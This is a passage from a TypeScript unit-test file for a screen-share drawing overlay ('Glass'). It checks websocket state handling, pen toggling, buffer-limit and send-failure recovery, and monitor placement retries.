    expect(glass.state).toEqual({ k: "drawing", output: "DP-1", pen: false });
    socket.receive({ t: "ink", gen, g: 1, m: { t: "down", x: 0.2, y: 0.2 } });
    expect(draw.ownInk()!.strokes).toHaveLength(2);
  });

  it("aborts resync cleanly and never throws when sendNow hits HARD_BUFFER_LIMIT or socket.send throws", () => {
    const { glass, draw, last } = setup();
    const pen = draw.penDown(me, 0.1, 0.1);
    if (pen.ok) draw.penUp(pen.gesture);
    glass.update(screen(STREAM), me);
    const socket = last();
    socket.readyState = 1;
    socket.bufferedAmount = 2 * 1024 * 1024;
    socket.receive({ t: "hello", app: "streamroom-glass", v: GLASS_VERSION });
    expect(glass.state).toEqual({ k: "missing" });
    expect((glass as unknown as { sync: { k: string } }).sync.k).toBe("idle");

    // Throwing socket.send in sendNow is caught and transitions to missing cleanly.
    glass.retry();
    const s2 = last();
    s2.readyState = 1;
    s2.send = () => { throw new Error("socket closed"); };
    expect(() => s2.receive({ t: "hello", app: "streamroom-glass", v: GLASS_VERSION })).not.toThrow();
    expect(glass.state).toEqual({ k: "missing" });
    expect((glass as unknown as { sync: { k: string } }).sync.k).toBe("idle");
  });

  it("does not cache a 0x0 monitor size as permanently not-monitor", () => {
    const { glass, sockets } = setup();
    let w = 0;
    let h = 0;
    const scr = { id: STREAM, getVideoTracks: () => [{ getSettings: () => ({ displaySurface: "monitor", width: w, height: h }) }] } as unknown as MediaStream;
    glass.update(scr, me);
    expect(sockets).toHaveLength(0);
    w = 2560;
    h = 1440;
    glass.update(scr, me);
    expect(sockets).toHaveLength(1);
    expect(glass.state).toEqual({ k: "connecting" });
  });

  it("toggles the desktop pen both on and off via setPen", () => {
    const { glass, last, live } = setup();
    const gen = live();
    glass.setPen(true);
    expect(last().sent.at(-1)).toEqual({ t: "pen", gen, on: true });
    glass.setPen(false);
    expect(last().sent.at(-1)).toEqual({ t: "pen", gen, on: false });
  });

  it("receives down then up then forget in board order when the author's RTC echo fails", () => {
    const { draw, toBob, last, live } = setup();
    const gen = live();
    const toObserver = new Channel();
    draw.channel(other, toObserver);
    toObserver.sent.length = 0;
    toBob.send = () => { throw new DOMException("OperationError"); };
    toBob.receive({ t: "down", s: me, v: STREAM, g: 1, x: 0.25, y: 0.5 });
    expect(toObserver.sent.map((d) => JSON.parse(d)).filter((m) => m.t === "ink").map((m) => m.m.t)).toEqual(["down", "up"]);
    expect(last().sent.map((m) => (m.t === "mark" ? (m.m as { t: string }).t : m.t))).toEqual(["down", "up", "forget"]);
    expect(last().sent.at(-1)).toEqual({ t: "forget", gen, a: bob });
    expect(draw.scene(me, 0).pointers).toEqual([]);
  });

  it("drops leave frames while snapshotting so leave or move+leave spam cannot overflow GLASS_QUEUE_LIMIT", () => {
    const { glass, draw, toBob, last } = setup();
    draw.penDown(me, 0.1, 0.1);
    glass.update(screen(STREAM), me);
    const socket = last();
    socket.readyState = 1;
    socket.bufferedAmount = GLASS_BUFFER;
    socket.receive({ t: "hello", app: "streamroom-glass", v: GLASS_VERSION });
    expect(socket.sent.filter((m) => m.t === "share")).toHaveLength(1);

    for (let i = 0; i < 15_000; i++) toBob.receive({ t: "leave", s: me });
    for (let i = 0; i < 15_000; i++) {
      toBob.receive({ t: "move", s: me, x: 0.2, y: 0.3 });
      toBob.receive({ t: "leave", s: me });
    }
    expect(socket.sent.filter((m) => m.t === "share")).toHaveLength(1);
    expect((glass as unknown as { sync: { bytes?: number } }).sync.bytes).toBe(0);
  });

  it("finalizes the returned gesture and does not store it if the socket disconnects while accepting a Glass down", () => {
    const { glass, draw, last, live } = setup();
    const gen = live();
    const socket = last();
    const origSend = socket.send.bind(socket);
    socket.send = (data: string) => {
      const msg = JSON.parse(data) as { t: string; m?: { t?: string } };
      if (msg.t === "mark" && msg.m?.t === "down") throw new DOMException("OperationError");
      origSend(data);
    };
    socket.receive({ t: "ink", gen, g: 39, m: { t: "down", x: 0.3, y: 0.4 } });
    expect(glass.state.k).toBe("missing");
    expect(socket.closed).toBe(true);
    expect(draw.ownInk()!.strokes).toHaveLength(1);
    expect(draw.ownInk()!.strokes[0]!.open).toBe(false);
    expect((glass as unknown as { stroke: unknown }).stroke).toBeNull();
  });

  it("resets pen on unplaced status and accepts pen updates while synced across a monitor unplug/replug cycle", () => {
    const { glass, last, live } = setup();
    const gen = live();
    const socket = last();
    socket.receive({ t: "pen", gen, on: true });
    expect(glass.state).toEqual({ k: "drawing", output: "DP-2", pen: true });

    // Monitor unplug sends status(unplaced), then pen(false) on the same generation.
    socket.receive({ t: "status", gen, output: null, why: "no-match", outputs: [] });
    socket.receive({ t: "pen", gen, on: false });
    expect(glass.state.k).toBe("unplaced");

    // Monitor replug returns with pen off (Glass sends only status(DP-2)).
    socket.receive({ t: "status", gen, output: "DP-2" });
    expect(glass.state).toEqual({ k: "drawing", output: "DP-2", pen: false });

    // A pen(true) arriving while synced before placement is also preserved when status(DP-2) arrives.
    socket.receive({ t: "status", gen, output: null, why: "no-match", outputs: [] });
    socket.receive({ t: "pen", gen, on: true });
    expect(glass.state.k).toBe("unplaced");
    socket.receive({ t: "status", gen, output: "DP-2" });
    expect(glass.state).toEqual({ k: "drawing", output: "DP-2", pen: true });
  });

  it("keeps the app's session and pen when the share's quality changes its size but not its shape", () => {
    const { glass, sockets, last } = setup();
    let w = 2560;
    let h = 1440;
    const scr = { id: STREAM, getVideoTracks: () => [{ readyState: "live", getSettings: () => ({ displaySurface: "monitor", width: w, height: h }) }] } as unknown as MediaStream;
    glass.update(scr, me);
    last().accept();
    last().receive({ t: "status", gen: 1, output: "DP-1" });
    last().receive({ t: "pen", gen: 1, on: true });
    expect(glass.state).toEqual({ k: "drawing", output: "DP-1", pen: true });
    const sent = last().sent.length;

    // "Lower quality": same monitor, smaller capture.
    w = 1280;
    h = 720;
    glass.update(scr, me);
    expect(sockets).toHaveLength(1);
    expect(last().sent.slice(sent)).toEqual([]);
    expect(glass.state).toEqual({ k: "drawing", output: "DP-1", pen: true });

    // A different shape is a different monitor: the app places the share again.
    w = 1080;
    h = 1920;
    glass.update(scr, me);
    expect(last().sent.slice(sent).map((m) => (m as { t: string }).t)).toEqual(["stop", "share", "synced"]);
  });

  it("shows the app putting its layer back up as connecting, not as a monitor it can't match", () => {
    const { glass, last } = setup();
    glass.update(screen(STREAM), me);
    last().accept();
    last().receive({ t: "status", gen: 1, output: "DP-1" });
    last().receive({ t: "pen", gen: 1, on: true });
    last().receive({ t: "status", gen: 1, output: null, why: "configuring", outputs: [] });
    expect(glass.state).toEqual({ k: "connecting" });
    last().receive({ t: "status", gen: 1, output: "DP-1" });
    expect(glass.state).toEqual({ k: "drawing", output: "DP-1", pen: false });
  });

  it("retries placement with new capture dimensions after no-match", () => {
    const { glass, last } = setup();
    const settings = { displaySurface: "monitor", width: 1920, height: 1080 };
    const scr = screen(STREAM, settings);
    glass.update(scr, me);
    const socket = last();
    socket.accept();
    socket.receive({ t: "status", gen: 1, output: "DP-1" });
    const placements = () => socket.sent.filter((m) => m.t === "share");
    const noMatch = { t: "status", output: null, why: "no-match", outputs: ["DP-1 1920×1098"] };

    settings.height = 1096;
    socket.receive({ ...noMatch, gen: 1 });
    expect(placements()).toMatchObject([{ w: 1920, h: 1080 }, { w: 1920, h: 1096 }]);
    expect(glass.state).toEqual({ k: "connecting" });

    socket.receive({ ...noMatch, gen: 2 });
    glass.update(scr, me);
    expect(placements()).toHaveLength(2);
    expect(glass.state).toMatchObject({ k: "unplaced", why: "no-match", share: "1920×1096" });

    settings.height = 1097;
    glass.update(scr, me);
    expect(placements()).toHaveLength(3);
    expect(placements().at(-1)).toMatchObject({ w: 1920, h: 1097 });
    socket.receive({ t: "status", gen: 3, output: "DP-1" });
    expect(glass.state).toEqual({ k: "drawing", output: "DP-1", pen: false });
  });

  it("retries a 0x0 monitor share until real dimensions arrive without another update, and cleans up on stop", () => {
    const { glass, sockets, timers, last } = setup();
    let w = 0;
    let h = 0;
    const scr = { id: STREAM, getVideoTracks: () => [{ readyState: "live", getSettings: () => ({ displaySurface: "monitor", width: w, height: h }) }] } as unknown as MediaStream;

    glass.update(scr, me);
    expect(glass.state).toEqual({ k: "not-monitor", surface: "monitor" });
    expect(sockets).toHaveLength(0);
    expect(timers).toHaveLength(1);

    // Still 0x0 on first retry: stays unattached and schedules another check.
    timers.shift()!.fn();
    expect(sockets).toHaveLength(0);
    expect(timers).toHaveLength(1);

    // Real size arrives without an explicit glass.update() call.
    w = 1920;
    h = 1080;
    timers.shift()!.fn();
    expect(sockets).toHaveLength(1);
    expect(glass.state).toEqual({ k: "connecting" });
    last().accept();
    expect(last().sent[0]).toMatchObject({ t: "share", w: 1920, h: 1080 });
    last().receive({ t: "status", gen: 1, output: "DP-1" });
    expect(glass.state).toEqual({ k: "drawing", output: "DP-1", pen: false });

    // Stopping a 0x0 share cancels retries so a stale timer never reconnects.
    w = 0;
    h = 0;
    const scr2 = { id: "s2", getVideoTracks: () => [{ readyState: "live", getSettings: () => ({ displaySurface: "monitor", width: w, height: h }) }] } as unknown as MediaStream;
    glass.update(scr2, me);
    expect(timers).toHaveLength(1);
    const stale = timers.shift()!;
    glass.update(null, me);
    w = 2560;
    h = 1440;
    stale.fn();
    expect(sockets).toHaveLength(1);
    expect(glass.state).toEqual({ k: "idle" });

    // Turning Glass on after a 0x0 monitor has since acquired dimensions connects immediately.
    glass.setEnabled(false);
    w = 0;
    h = 0;
    const scr3 = { id: "s3", getVideoTracks: () => [{ readyState: "live", getSettings: () => ({ displaySurface: "monitor", width: w, height: h }) }] } as unknown as MediaStream;
    glass.update(scr3, me);
    w = 2560;
    h = 1440;
    glass.setEnabled(true);
    expect(sockets).toHaveLength(2);
    expect(glass.state).toEqual({ k: "connecting" });
  });
});
